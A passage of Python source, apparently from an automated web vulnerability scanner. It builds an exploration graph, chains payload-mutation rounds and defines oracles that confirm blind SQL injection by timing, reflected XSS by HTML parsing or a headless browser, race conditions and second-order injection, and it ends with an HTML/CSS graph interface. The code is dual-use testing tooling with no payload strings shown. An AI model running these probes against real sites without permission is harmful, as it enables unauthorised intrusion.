                        {"actor": "primary", "action": "GET", "endpoint": (seq_endpoints or [None])[0], "status": p.get("status"), "denied": p.get("denied")},
                        {"actor": "secondary", "action": "GET", "endpoint": (seq_endpoints or [None])[0], "status": s.get("status") if s else None, "denied": s.get("denied") if s else None},
                        {"actor": "anonymous", "action": "GET", "endpoint": (seq_endpoints or [None])[0], "status": a.get("status"), "denied": a.get("denied")},
                    ],
                    "outcome": outcome,
                }
            )

    # Round-to-round feedback mutation chain as executable state sequence.
    rounds = sorted(list(round_reports or []), key=lambda r: r.get("round", 0))
    for i in range(1, len(rounds)):
        prev, cur = rounds[i - 1], rounds[i]
        derived = cur.get("derived_from_analysis_round")
        if not derived:
            continue
        seq = {
            "id": f"adaptive_round_{cur.get('round')}",
            "kind": "observe_feedback_mutate_reexecute",
            "source_round": prev.get("round"),
            "target_round": cur.get("round"),
            "steps": [
                {"step": "observe", "anomalies": prev.get("anomalous_responses"), "signals": len(prev.get("signals") or [])},
                {"step": "analyze", "analysis_round": derived},
                {"step": "mutate", "payloads": cur.get("feedback_mutations") or 0, "derived_from": derived},
                {"step": "reexecute", "payloads_tested": cur.get("payloads_tested")},
            ],
            "outcome": "linked" if cur.get("payloads_tested") else "empty",
        }
        sequences.append(seq)

    def sequence_endpoint_depth(seq: Dict[str, Any]) -> int:
        eps = {str(e) for e in (seq.get("endpoints") or []) if e}
        for step in seq.get("steps") or []:
            if not isinstance(step, dict):
                continue
            for key in ("endpoint", "url", "path"):
                if step.get(key):
                    eps.add(str(step.get(key)))
        return len(eps)

    verified_outcomes = ("linked", "cross-user-accessible", "denied-or-different")
    verified_sequences = [s for s in sequences if s.get("outcome") in verified_outcomes]
    chain_depth = max((sequence_endpoint_depth(s) for s in verified_sequences), default=(1 if findings else 0))
    mapped_ep_count = sum(1 for n in nodes.values() if n.get("mapped") and n.get("type") == "endpoint")
    mapped_param_count = sum(1 for n in nodes.values() if n.get("type") == "parameter" and n.get("id", "").startswith("parameter:ep"))
    mapped_rel_count = sum(1 for e in edges if e.get("hypothesis"))
    mapped_ids = {n.get("id") for n in nodes.values() if n.get("mapped") and n.get("type") == "endpoint"}
    adj: Dict[str, List[str]] = {str(i): [] for i in mapped_ids}
    for e in edges:
        if not e.get("hypothesis"):
            continue
        a, b = str(e.get("from") or ""), str(e.get("to") or "")
        if a in adj and b in adj:
            if b not in adj[a]:
                adj[a].append(b)
            if a not in adj[b]:
                adj[b].append(a)

    def _longest_mapped_chain() -> int:
        best = 0
        for start in adj:
            stack = [(start, {start})]
            while stack:
                node, seen = stack.pop()
                if len(seen) > best:
                    best = len(seen)
                if len(seen) >= 25:
                    continue
                for nxt in adj.get(node) or []:
                    if nxt not in seen:
                        stack.append((nxt, seen | {nxt}))
        return best

    mapped_chain_depth = max(1 if mapped_ep_count else 0, _longest_mapped_chain())
    # Pattern summary helper for brain/prompt use.
    summary = {
        "nodes": len(nodes),
        "edges": len(edges),
        "endpoints": sum(1 for n in nodes.values() if n.get("type") == "endpoint"),
        "mapped_endpoints": mapped_ep_count,
        "mapped_parameters": mapped_param_count,
        "mapped_relationships": mapped_rel_count,
        "mapped_chain_depth": mapped_chain_depth,
        "identities": sum(1 for n in nodes.values() if n.get("type") == "identity"),
        "responses": sum(1 for n in nodes.values() if n.get("type") == "response"),
        "observations": sum(1 for n in nodes.values() if n.get("type") == "observation"),
        "resources": len(resources),
        "findings": sum(1 for n in nodes.values() if n.get("type") == "finding"),
        "sequences": len(sequences),
        "sequences_executed": sum(1 for s in sequences if s.get("outcome") in ("linked", "cross-user-accessible", "denied-or-different")),
        "chain_depth": chain_depth,
        "multi_parameter_hits": multi_param_hits,
        "resource_values": [str(r.get("value"))[:120] for r in resources[:10]],
    }
    return {
        "nodes": list(nodes.values()),
        "edges": edges,
        "resources": resources,
        "sequences": sequences,
        "summary": summary,
    }


def save_state_graph(path: str, graph: Dict[str, Any]) -> None:
    with open(path, "w", encoding="utf-8") as fh:
        json.dump(graph, fh, ensure_ascii=False, indent=2)


# ---------------------------------------------------------------------------
# 5. Verification oracles beyond SSRF
# ---------------------------------------------------------------------------
def timing_oracle(
    probe_fn: Callable[[str], Dict[str, Any]],
    payload: str,
    baseline_payload: str = "__zipia_oracle_baseline__",
    samples: int = 3,
    min_delta: float = 1.2,
    min_margin: float = 0.25,
) -> Dict[str, Any]:
    """Statistical multi-sample timing oracle for blind/time-based SQLi.

    Confirms only when every payload sample is slower than every baseline
    sample by a margin and the median delta exceeds `min_delta` seconds.
    """
    samples = max(2, min(5, int(samples)))
    base_times: List[float] = []
    pay_times: List[float] = []
    pay_meta: List[Dict[str, Any]] = []
    for _ in range(samples):
        t0 = time.perf_counter()
        res = probe_fn(baseline_payload)
        base_times.append(time.perf_counter() - t0)
        if res.get("error"):
            # Keep timing but note fetch error.
            pass
    for _ in range(samples):
        t0 = time.perf_counter()
        res = probe_fn(payload)
        pay_times.append(time.perf_counter() - t0)
        pay_meta.append({"status": res.get("status"), "length": res.get("length"), "error": res.get("error", "")})
    base_med = statistics.median(base_times)
    pay_med = statistics.median(pay_times)
    delta = pay_med - base_med
    errors = all(bool(m.get("error")) for m in pay_meta)
    confirmed = bool(
        not errors
        and delta >= float(min_delta)
        and min(pay_times) > max(base_times) + float(min_margin)
    )
    return {
        "type": "timing_blind_sqli",
        "payload": payload[:200],
        "confirmed": confirmed,
        "baseline_times": [round(t, 3) for t in base_times],
        "payload_times": [round(t, 3) for t in pay_times],
        "baseline_median_s": round(base_med, 3),
        "payload_median_s": round(pay_med, 3),
        "delta_median_s": round(delta, 3),
        "threshold_s": float(min_delta),
        "samples": samples,
        "statuses": [m.get("status") for m in pay_meta],
        "evidence": (
            f"median baseline {base_med:.2f}s vs payload {pay_med:.2f}s "
            f"(delta {delta:.2f}s over {samples} samples)"
        ),
    }


class _XSSParser(HTMLParser):
    def __init__(self, marker: str):
        super().__init__(convert_charrefs=False)
        self.marker = marker.lower()
        self.hits: List[str] = []
        self.in_script = False
        self.script_buf = ""

    def handle_starttag(self, tag: str, attrs: List[Tuple[str, Optional[str]]]) -> None:
        low = tag.lower()
        if low == "script":
            self.in_script = True
            self.script_buf = ""
        for name, value in attrs:
            n = (name or "").lower()
            v = (value or "").lower()
            if n.startswith("on") and (self.marker in v or not self.marker):
                self.hits.append(f"<{low} {n}=...>")
            if low in ("svg", "iframe", "object", "embed", "img", "body") and n in ("src", "data", "href") and ("javascript:" in v or self.marker in v):
                self.hits.append(f"<{low} {n}=...>")
        if self.marker and self.marker in (self.get_starttag_text() or "").lower() and any((n or "").lower().startswith("on") for n, _ in attrs):
            self.hits.append(f"<{low} ...{self.marker[:40]}>")

    def handle_data(self, data: str) -> None:
        if self.in_script:
            self.script_buf += data
            if self.marker and self.marker in self.script_buf.lower():
                self.hits.append("<script>...</script>")

    def handle_endtag(self, tag: str) -> None:
        if tag.lower() == "script":
            self.in_script = False


def dom_xss_oracle(payload: str, body: str) -> Dict[str, Any]:
    """Static DOM/HTML-context verification for unescaped XSS reflections."""
    dec = _decoded(payload)
    low_body = (body or "").lower()
    marker = dec.lower()[:60]
    parser = _XSSParser(marker)
    try:
        parser.feed(body or "")
        parser.close()
    except Exception:
        pass
    raw_present = bool(marker) and marker in low_body and not any(
        enc in low_body for enc in (marker.replace("<", "&lt;"), marker.replace("<", "\\u003c"))
    )
    confirmed = bool(parser.hits and raw_present)
    return {
        "type": "xss_dom_static",
        "payload": payload[:200],
        "confirmed": confirmed,
        "evidence": (
            "unescaped active HTML context: " + ", ".join(parser.hits[:3])
            if confirmed
            else "no active handler/script context with raw payload found"
        ),
        "contexts": parser.hits[:5],
    }


def browser_xss_oracle(url: str, marker: str, timeout_s: float = 8.0) -> Dict[str, Any]:
    """Optional headless-browser execution oracle (Playwright if installed).

    Returns status=unavailable when Playwright/Chromium is not present, and
    status=skipped when URL/marker are missing. A dialog/execution marker is
    required for confirmation.
    """
    if not url or not marker:
        return {"type": "xss_browser", "status": "skipped", "confirmed": False, "evidence": "missing url/marker"}
    try:
        from playwright.sync_api import sync_playwright  # type: ignore
    except Exception:
        return {"type": "xss_browser", "status": "unavailable", "confirmed": False, "evidence": "playwright not installed"}
    triggered: Dict[str, Any] = {"hit": False, "detail": ""}
    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True)
            page = browser.new_page()
            page.on("dialog", lambda d: (triggered.update({"hit": True, "detail": d.message or marker}), d.dismiss()))
            page.goto(url, timeout=int(timeout_s * 1000), wait_until="domcontentloaded")
            page.wait_for_timeout(1200)
            content = page.content()
            browser.close()
        confirmed = bool(triggered["hit"] or (marker and marker in content))
        return {
            "type": "xss_browser",
            "status": "completed",
            "url": url[:240],
            "confirmed": confirmed,
            "evidence": "browser execution/dialog triggered" if triggered["hit"] else ("marker present in DOM" if confirmed else "no script execution observed"),
        }
    except Exception as exc:
        return {"type": "xss_browser", "status": "failed", "confirmed": False, "evidence": str(exc)[:160]}


def race_oracle(
    probe_fn: Callable[[str], Dict[str, Any]],
    payload: str,
    concurrency: int = 5,
) -> Dict[str, Any]:
    """Concurrent state oracle: detects inconsistent state under concurrency.

    Sends the same payload concurrently and compares response bodies. It is
    read-only unless the user explicitly supplies a state-changing request.
    Confirmation requires >=2 distinct non-error response states.
    """
    concurrency = max(2, min(12, int(concurrency)))

    def one(_: int) -> Dict[str, Any]:
        t0 = time.perf_counter()
        res = probe_fn(payload)
        return {
            "status": res.get("status"),
            "length": res.get("length"),
            "body": str(res.get("body") or ""),
            "error": res.get("error", ""),
            "seconds": round(time.perf_counter() - t0, 3),
        }

    with ThreadPoolExecutor(max_workers=concurrency) as pool:
        results = list(pool.map(one, range(concurrency)))
    states = set()
    for r in results:
        if r.get("error"):
            continue
        sig = (r.get("status"), r.get("length"), hashlib.sha256(r.get("body", "").encode("utf-8", "replace")).hexdigest()[:12])
        states.add(sig)
    confirmed = len(states) >= 2
    return {
        "type": "race_concurrent_state",
        "payload": payload[:200],
        "concurrency": concurrency,
        "confirmed": confirmed,
        "distinct_states": len(states),
        "statuses": [r.get("status") for r in results],
        "seconds": [r.get("seconds") for r in results],
        "evidence": f"{len(states)} distinct response state(s) across {concurrency} concurrent requests",
    }


def second_order_oracle(
    probe_fns: Sequence[Callable[[], Dict[str, Any]]],
    marker: str,
    delay_s: float = 0.0,
) -> Dict[str, Any]:
    """Delayed observation oracle: re-fetch follow-up endpoints for a stored marker."""
    if delay_s > 0:
        time.sleep(min(30.0, float(delay_s)))
    marker = str(marker or "")
    checks: List[Dict[str, Any]] = []
    confirmed = False
    for idx, fn in enumerate(list(probe_fns or [])[:8]):
        try:
            res = fn()
        except Exception as exc:
            checks.append({"index": idx, "confirmed": False, "error": str(exc)[:120]})
            continue
        body = str(res.get("body") or "")
        hit = bool(marker and marker in body)
        if hit:
            confirmed = True
        checks.append(
            {
                "index": idx,
                "confirmed": hit,
                "status": res.get("status"),
                "length": res.get("length"),
                "matched_marker": hit,
            }
        )
    return {
        "type": "second_order_stored_observation",
        "marker": marker[:80],
        "delay_s": delay_s,
        "confirmed": confirmed,
        "checks": checks,
        "evidence": (
            "stored marker observed on delayed follow-up"
            if confirmed
            else "marker not observed on follow-up endpoints"
        ),
    }


# ---------------------------------------------------------------------------
# Live exploration graph visualization
# ---------------------------------------------------------------------------
def graph_ui_payload(
    graph: Dict[str, Any],
    *,
    target_url: str = "",
    version: str = "",
    generated_at: str = "",
    live: bool = True,
    revision: int = 0,
) -> Dict[str, Any]:
    """Build the UI/API payload for a state graph."""
    nodes = []
    for raw in (graph or {}).get("nodes") or []:
        if not isinstance(raw, dict):
            continue
        nid = str(raw.get("id") or "")
        if not nid:
            continue
        extra = {
            k: v
            for k, v in raw.items()
            if k not in ("id", "type", "label")
            and not isinstance(v, (dict, list))
        }
        tags = raw.get("risk_tags") or raw.get("tags") or []
        nodes.append(
            {
                "id": nid,
                "type": str(raw.get("type") or "node"),
                "label": str(raw.get("label") or nid)[:240],
                "risk_tags": [str(t) for t in (tags or [])][:8],
                "extra": extra,
            }
        )
    edges = []
    for raw in (graph or {}).get("edges") or []:
        if not isinstance(raw, dict):
            continue
        src = str(raw.get("from") or "")
        dst = str(raw.get("to") or "")
        if not src or not dst:
            continue
        edges.append(
            {
                "from": src,
                "to": dst,
                "type": str(raw.get("type") or "edge"),
                "label": str(raw.get("label") or raw.get("type") or "")[:160],
            }
        )
    return {
        "nodes": nodes,
        "edges": edges,
        "summary": (graph or {}).get("summary") or {},
        "sequences": (graph or {}).get("sequences") or [],
        "target": target_url,
        "version": version,
        "generated_at": generated_at,
        "live": bool(live),
        "revision": int(revision or 0),
    }


def build_graph_html(
    graph: Dict[str, Any],
    *,
    target_url: str = "",
    version: str = "",
    generated_at: str = "",
    live: bool = True,
    revision: int = 0,
) -> str:
    """Render the full-stack interactive graph app with Claude's exact shell UI/UX."""
    payload = graph_ui_payload(
        graph,
        target_url=target_url,
        version=version,
        generated_at=generated_at,
        live=live,
        revision=revision,
    )
    data_json = json.dumps(payload, ensure_ascii=False, separators=(",", ":")).replace("</", "<\\/")
    safe_target = html.escape(target_url or "target")
    safe_version = html.escape(version or "")
    safe_time = html.escape(generated_at or "")
    template = r"""<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Zipia Graph - __TARGET__</title>
<style>
  :root {
    --bg: #f5f5f5; --panel: #ffffff; --panel-2: #fafafa; --ink: #0a0a0a;
    --muted: #6b6b6b; --line: #e5e5e5; --line-strong: #cfcfcf;
    --accent: #0a0a0a; --accent-2: #404040; --good: #0a0a0a; --on-accent: #ffffff;
    --shadow: 0 10px 30px rgba(0, 0, 0, .08);
    --shadow-soft: 0 2px 8px rgba(0, 0, 0, .05);
    --radius: 14px; --radius-sm: 10px;
    --n-goal:#7c3aed;--n-intent:#2563eb;--n-fact:#16a34a;--n-finding:#dc2626;--n-identity:#c026d3;--n-endpoint:#0284c7;--n-parameter:#65a30d;--n-response:#0891b2;--n-observation:#d97706;--n-resource:#ea580c;--n-sequence:#0d9488;--n-node:#64748b;
  }
  @media (prefers-color-scheme: dark) {
    :root {
      --bg: #0a0a0a; --panel: #111111; --panel-2: #171717; --ink: #ededed;
      --muted: #9a9a9a; --line: #262626; --line-strong: #3a3a3a;
      --accent: #fafafa; --accent-2: #d4d4d4; --good: #fafafa; --on-accent: #0a0a0a;
      --shadow: 0 12px 34px rgba(0, 0, 0, .5);
      --shadow-soft: 0 2px 8px rgba(0, 0, 0, .3);
      --n-goal:#a78bfa;--n-intent:#60a5fa;--n-fact:#4ade80;--n-finding:#f87171;--n-identity:#e879f9;--n-endpoint:#38bdf8;--n-parameter:#a3e635;--n-response:#22d3ee;--n-observation:#fbbf24;--n-resource:#fb923c;--n-sequence:#2dd4bf;--n-node:#94a3b8;
    }
  }
  * { box-sizing: border-box; }
  html, body { height: 100%; }
  body { margin: 0; font-family: Inter, ui-sans-serif, system-ui, -apple-system, "Segoe UI", Roboto, sans-serif; background: var(--bg); color: var(--ink); overflow: hidden; }
  button, input { font: inherit; }
  header { height: 64px; padding: 0 18px; background: var(--panel); border-bottom: 1px solid var(--line); display: flex; align-items: center; gap: 14px; position: relative; z-index: 10; }
  .brand-mark { width: 34px; height: 34px; border-radius: 11px; background: var(--accent); color: var(--on-accent); display: grid; place-items: center; font-weight: 800; font-size: 15px; flex: none; }
  .brand-text { display: flex; flex-direction: column; line-height: 1.15; }
  .brand-text strong { font-size: 15px; letter-spacing: -.01em; }
  .brand-text span { font-size: 11px; color: var(--muted); }
  .target-chip { flex: 1; min-width: 0; max-width: 520px; background: var(--panel-2); border: 1px solid var(--line); border-radius: 999px; padding: 7px 13px; color: var(--muted); font-size: 12px; white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
  .header-spacer { flex: 1; }
  .stat-chip, .live-chip { display: inline-flex; align-items: center; gap: 7px; border-radius: 999px; padding: 7px 12px; font-size: 12px; font-weight: 650; background: var(--panel-2); border: 1px solid var(--line); color: var(--muted); white-space: nowrap; }
  .live-chip { color: var(--ink); }
  .live-dot { width: 8px; height: 8px; border-radius: 50%; background: var(--ink); box-shadow: 0 0 0 4px color-mix(in srgb, var(--ink) 12%, transparent); animation: pulse 1.8s ease-in-out infinite; }
  @keyframes pulse { 50% { opacity: .35; } }
  .menu-btn { display: none; width: 36px; height: 36px; border: 1px solid var(--line); background: var(--panel); border-radius: 10px; cursor: pointer; color: var(--ink); align-items: center; justify-content: center; }
  .shell { height: calc(100% - 64px); display: grid; grid-template-columns: 292px minmax(0, 1fr); }
  aside { background: var(--panel); border-right: 1px solid var(--line); padding: 16px; display: flex; flex-direction: column; gap: 16px; overflow: auto; z-index: 8; }
  aside h3 { margin: 0 0 8px; font-size: 11px; letter-spacing: .08em; text-transform: uppercase; color: var(--muted); font-weight: 700; }
  .search-wrap { position: relative; }
  .search-wrap svg { position: absolute; left: 11px; top: 50%; transform: translateY(-50%); color: var(--muted); pointer-events: none; }
  .search { width: 100%; padding: 10px 12px 10px 34px; border-radius: 11px; border: 1px solid var(--line); background: var(--panel-2); color: var(--ink); font-size: 12.5px; outline: none; transition: border-color .15s, box-shadow .15s; }
  .search:focus { border-color: var(--accent); box-shadow: 0 0 0 3px color-mix(in srgb, var(--accent) 16%, transparent); }
  .filter-list { display: flex; flex-direction: column; gap: 6px; }
  .filter-btn { width: 100%; display: flex; align-items: center; gap: 9px; border: 1px solid transparent; background: transparent; color: var(--ink); border-radius: 10px; padding: 8px 9px; cursor: pointer; font-size: 12.5px; text-align: left; transition: background .12s, border-color .12s, opacity .12s; }
  .filter-btn:hover { background: var(--panel-2); border-color: var(--line); }
  .filter-btn.off { opacity: .38; }
  .dot { width: 10px; height: 10px; border-radius: 4px; flex: none; }
  .filter-btn .count { margin-left: auto; color: var(--muted); font-size: 11px; font-variant-numeric: tabular-nums; }
  .edge-key { display: flex; align-items: center; gap: 8px; font-size: 11.5px; color: var(--muted); padding: 3px 0; }
  .edge-key .line { width: 22px; height: 3px; border-radius: 2px; flex: none; }
  .edge-key .count { margin-left: auto; font-variant-numeric: tabular-nums; }
  .side-card { background: var(--panel-2); border: 1px solid var(--line); border-radius: 12px; padding: 10px 12px; font-size: 11.5px; color: var(--muted); line-height: 1.55; }
  .side-card strong { color: var(--ink); }
  .sidebar-footer { margin-top: auto; }
  main { position: relative; min-width: 0; min-height: 0; overflow: hidden; background: radial-gradient(circle at 1px 1px, var(--line-strong) 1px, transparent 0) 0 0 / 24px 24px; }
  #canvas { width: 100%; height: 100%; display: block; cursor: grab; touch-action: none; }
  #canvas.dragging { cursor: grabbing; }
  .toolbar { position: absolute; left: 16px; bottom: 16px; display: flex; flex-direction: column; gap: 7px; z-index: 4; }
  .toolbar button { width: 38px; height: 38px; border-radius: 11px; border: 1px solid var(--line); background: var(--panel); color: var(--ink); font-weight: 750; cursor: pointer; box-shadow: var(--shadow-soft); transition: transform .1s, border-color .12s; }
  .toolbar button:hover { border-color: var(--line-strong); transform: translateY(-1px); }
  .toolbar button:focus-visible, .filter-btn:focus-visible, .search:focus-visible { outline: 2px solid var(--accent); outline-offset: 1px; }
  .hud-hint { position: absolute; left: 66px; bottom: 18px; z-index: 4; font-size: 11px; color: var(--muted); background: color-mix(in srgb, var(--panel) 85%, transparent); border: 1px solid var(--line); padding: 7px 11px; border-radius: 999px; backdrop-filter: blur(8px); }
  .minimap { position: absolute; right: 16px; bottom: 16px; width: 190px; height: 124px; background: color-mix(in srgb, var(--panel) 88%, transparent); border: 1px solid var(--line); border-radius: 13px; box-shadow: var(--shadow-soft); padding: 7px; z-index: 4; backdrop-filter: blur(8px); }
  .minimap svg { width: 100%; height: 100%; display: block; border-radius: 8px; background: color-mix(in srgb, var(--panel-2) 70%, transparent); cursor: crosshair; }
  .inspector { position: absolute; top: 16px; right: 16px; width: min(360px, calc(100% - 32px)); max-height: calc(100% - 170px); background: var(--panel); border: 1px solid var(--line); border-radius: var(--radius); box-shadow: var(--shadow); padding: 16px; z-index: 6; transform: translateX(calc(100% + 26px)); transition: transform .22s ease; display: flex; flex-direction: column; gap: 12px; }
  .inspector.open { transform: translateX(0); }
  .inspector-head { display: flex; align-items: flex-start; gap: 10px; }
  .inspector-head .badge-dot { width: 12px; height: 12px; border-radius: 4px; margin-top: 3px; flex: none; }
  .inspector-head h4 { margin: 0; font-size: 13.5px; line-height: 1.35; word-break: break-word; }
  .inspector-head small { display: block; color: var(--muted); font-size: 10.5px; text-transform: uppercase; letter-spacing: .07em; margin-top: 2px; }
  .icon-btn { border: 0; background: transparent; color: var(--muted); cursor: pointer; font-size: 18px; line-height: 1; padding: 2px 4px; border-radius: 8px; margin-left: auto; }
  .icon-btn:hover { background: var(--panel-2); color: var(--ink); }
  .inspector-tags { display: flex; flex-wrap: wrap; gap: 6px; }
  .tag { font-size: 10.5px; font-weight: 650; padding: 4px 8px; border-radius: 999px; background: var(--panel-2); border: 1px solid var(--line); color: var(--muted); }
  .kv-grid { display: grid; grid-template-columns: 112px minmax(0, 1fr); gap: 6px 10px; font-size: 11.5px; }
  .kv-grid dt { color: var(--muted); }
  .kv-grid dd { margin: 0; color: var(--ink); word-break: break-word; }
  .json-box { margin: 0; padding: 10px; border-radius: 10px; background: var(--panel-2); border: 1px solid var(--line); font-size: 10.5px; line-height: 1.5; max-height: 190px; overflow: auto; white-space: pre-wrap; word-break: break-word; color: var(--muted); }
  .empty-state { position: absolute; inset: 0; display: none; align-items: center; justify-content: center; flex-direction: column; gap: 8px; color: var(--muted); pointer-events: none; }
  .empty-state.show { display: flex; }
  .empty-state strong { color: var(--ink); font-size: 14px; }
  .empty-state span { font-size: 12px; }
  .node-card { --c: var(--accent); display: flex; flex-direction: column; width: 100%; height: 100%; border-radius: 13px; background: color-mix(in srgb, var(--c) 9%, var(--panel)); border: 1.5px solid color-mix(in srgb, var(--c) 45%, var(--line)); box-shadow: 0 3px 10px rgba(0, 0, 0, .06); padding: 9px 11px 8px 16px; position: relative; overflow: hidden; cursor: pointer; transition: border-color .12s, box-shadow .12s, transform .12s, background-color .12s; }
  .node-card:hover { border-color: var(--c); background: color-mix(in srgb, var(--c) 14%, var(--panel)); box-shadow: 0 9px 20px rgba(0, 0, 0, .12); transform: translateY(-2px); }
  .node-card:active { transform: translateY(0); }
  .node-card:focus-visible { outline: none; border-color: var(--accent); box-shadow: 0 0 0 3px color-mix(in srgb, var(--accent) 22%, transparent), 0 9px 20px rgba(0, 0, 0, .12); }
  .node-card.selected { border-color: var(--c); background: color-mix(in srgb, var(--c) 18%, var(--panel)); box-shadow: 0 0 0 3px color-mix(in srgb, var(--c) 45%, transparent), 0 0 26px color-mix(in srgb, var(--c) 60%, transparent), 0 9px 24px rgba(0, 0, 0, .18); }
  .node-group.related .node-card { border-color: color-mix(in srgb, var(--c) 78%, var(--line)); background: color-mix(in srgb, var(--c) 12%, var(--panel)); box-shadow: 0 0 0 2px color-mix(in srgb, var(--c) 28%, transparent), 0 0 16px color-mix(in srgb, var(--c) 30%, transparent), 0 4px 12px rgba(0, 0, 0, .08); }
  .node-group.faded { opacity: .16; }
  .node-group.faded .node-card { box-shadow: none; }
  .node-accent { position: absolute; left: 0; top: 0; bottom: 0; width: 7px; border-radius: 13px 0 0 13px; }
  .node-head { display: flex; align-items: center; gap: 7px; margin-bottom: 6px; flex: none; }
  .node-head .dot { width: 9px; height: 9px; }
  .node-cat { font-size: 9.5px; font-weight: 800; letter-spacing: .09em; text-transform: uppercase; color: var(--c); }
  .node-risk { margin-left: auto; font-size: 9px; font-weight: 750; padding: 2px 7px; border-radius: 999px; background: var(--panel-2); color: var(--muted); border: 1px solid var(--line); white-space: nowrap; }
  .node-risk.risk-low { color: var(--muted); background: var(--panel-2); border-color: var(--line); }
  .node-risk.risk-med { color: var(--ink); background: var(--panel); border-color: var(--ink); }
  .node-risk.risk-high { color: var(--on-accent); background: var(--accent); border-color: var(--accent); }
  .node-title { font-size: 11.75px; font-weight: 650; line-height: 1.4; color: var(--ink); display: -webkit-box; -webkit-line-clamp: 2; -webkit-box-orient: vertical; overflow: hidden; overflow-wrap: anywhere; flex: none; max-height: 2.8em; }
  .node-tags { display: flex; gap: 5px; margin-top: auto; padding-top: 6px; flex: none; min-height: 22px; overflow: hidden; white-space: nowrap; align-items: center; }
  .node-tag { font-size: 9.5px; font-weight: 650; color: var(--ink); background: color-mix(in srgb, var(--c) 14%, var(--panel)); border: 1px solid color-mix(in srgb, var(--c) 35%, var(--line)); border-radius: 999px; padding: 2px 8px; flex: none; line-height: 1.3; }
  .node-tag-more { font-size: 9.5px; font-weight: 700; color: var(--muted); flex: none; }
  .edge-path { fill: none; stroke-width: 1.8; opacity: .62; transition: opacity .12s, stroke-width .12s; }
  .edge-group:hover .edge-path { opacity: 1; stroke-width: 2.6; }
  .edge-label { font-size: 8.5px; fill: var(--muted); paint-order: stroke; stroke: var(--bg); stroke-width: 3.5px; stroke-linejoin: round; opacity: 0; transition: opacity .12s; pointer-events: none; }
  .edge-group:hover .edge-label { opacity: 1; }
  .edge-group.faded { opacity: .1; pointer-events: none; }
  .edge-group.connected .edge-path { opacity: 1; stroke-width: 3; }
  .edge-group.connected .edge-label { opacity: 1; font-weight: 700; fill: var(--ink); }
  .node-group, .edge-group { transition: opacity .15s; }
  .dimmed { opacity: .1 !important; pointer-events: none; }
  .hidden { display: none !important; }
  .scrim { display: none; }
  .top-tabs { display: flex; gap: 4px; background: var(--panel-2); border: 1px solid var(--line); border-radius: 999px; padding: 4px; }
  .top-tabs button { border: 0; background: transparent; color: var(--muted); padding: 7px 12px; border-radius: 999px; font-size: 12px; font-weight: 650; cursor: pointer; }
  .top-tabs button.active { background: var(--panel); color: var(--ink); box-shadow: var(--shadow-soft); }
  .view-panel { position: absolute; inset: 0; background: var(--bg); z-index: 5; padding: 22px; overflow: auto; display: none; }
  .view-panel.active { display: block; }
  .view-panel h2 { margin: 0 0 14px; font-size: 18px; }
  .view-panel .sub { color: var(--muted); font-size: 12px; margin: -8px 0 16px; }
  .cards-grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(190px, 1fr)); gap: 12px; margin-bottom: 16px; }
  .metric-card { background: var(--panel); border: 1px solid var(--line); border-radius: var(--radius-sm); padding: 14px; }
  .metric-card .k { font-size: 10px; text-transform: uppercase; letter-spacing: .08em; color: var(--muted); font-weight: 700; }
  .metric-card .v { font-size: 24px; font-weight: 750; margin-top: 4px; }
  .data-table { width: 100%; border-collapse: collapse; background: var(--panel); border: 1px solid var(--line); border-radius: var(--radius-sm); overflow: hidden; font-size: 12px; }
  .data-table th, .data-table td { text-align: left; padding: 9px 11px; border-bottom: 1px solid var(--line); vertical-align: top; }
  .data-table th { background: var(--panel-2); color: var(--muted); font-size: 10.5px; text-transform: uppercase; letter-spacing: .06em; }
  .sev { font-weight: 750; font-size: 10px; padding: 2px 7px; border-radius: 999px; border: 1px solid var(--line); }
  .sev.critical, .sev.high { color: var(--on-accent); background: var(--accent); border-color: var(--accent); }
  .sev.medium { color: var(--ink); background: var(--panel); border-color: var(--ink); }
  .sev.low, .sev.info { color: var(--muted); background: var(--panel-2); border-color: var(--line); }
  .activity-item { display: flex; gap: 10px; padding: 9px 12px; border-bottom: 1px solid var(--line); font-size: 12px; background: var(--panel); }
  .activity-item .when { color: var(--muted); min-width: 76px; font-variant-numeric: tabular-nums; }
  .activity-item .kind { font-size: 10px; text-transform: uppercase; color: var(--accent); min-width: 70px; font-weight: 700; }
  .fbar { display: flex; flex-wrap: wrap; gap: 8px; align-items: center; margin-bottom: 14px; }
  .fchip { border: 1px solid var(--line); background: var(--panel); color: var(--muted); border-radius: 999px; padding: 6px 12px; font-size: 11.5px; font-weight: 650; cursor: pointer; }
  .fchip.on { background: var(--accent); color: var(--on-accent); border-color: var(--accent); }
  .fbtn { border: 1px solid var(--line-strong); background: var(--panel); color: var(--ink); border-radius: 9px; padding: 6px 11px; font-size: 11.5px; font-weight: 650; cursor: pointer; }
  .fbtn:hover { border-color: var(--ink); }
  .fbar .fbtn.right { margin-left: auto; }
  .fcard { background: var(--panel); border: 1px solid var(--line); border-radius: var(--radius-sm); margin-bottom: 12px; overflow: hidden; }
  .fhead { display: flex; align-items: center; gap: 10px; padding: 12px 14px; cursor: pointer; }
  .fhead:hover { background: var(--panel-2); }
  .fhead .ttl { font-size: 13px; font-weight: 700; line-height: 1.35; flex: 1; min-width: 0; overflow-wrap: anywhere; }
  .fhead .meta { font-size: 11px; color: var(--muted); white-space: nowrap; }
  .fhead .chev { color: var(--muted); transition: transform .15s; }
  .fcard.open .chev { transform: rotate(90deg); }
  .fbody { display: none; padding: 4px 16px 16px; border-top: 1px solid var(--line); }
  .fcard.open .fbody { display: block; }
  .fsec { margin-top: 14px; }
  .fsec h5 { margin: 0 0 6px; font-size: 10.5px; letter-spacing: .08em; text-transform: uppercase; color: var(--muted); font-weight: 750; display: flex; align-items: center; gap: 8px; }
  .fsec p { margin: 0; font-size: 12.5px; line-height: 1.6; white-space: pre-wrap; overflow-wrap: anywhere; }
  .fsec ol { margin: 0; padding-left: 20px; font-size: 12.5px; line-height: 1.7; }
  .fcode { margin: 0; padding: 12px; border-radius: 9px; background: var(--panel-2); border: 1px solid var(--line); font: 11.5px/1.55 ui-monospace, SFMono-Regular, Menlo, Consolas, monospace; white-space: pre-wrap; overflow-wrap: anywhere; max-height: 320px; overflow: auto; }
  .fcopy { margin-left: auto; border: 1px solid var(--line); background: var(--panel); color: var(--muted); border-radius: 7px; padding: 2px 8px; font-size: 10px; font-weight: 700; cursor: pointer; text-transform: none; letter-spacing: 0; }
  .fcopy:hover { color: var(--ink); border-color: var(--ink); }
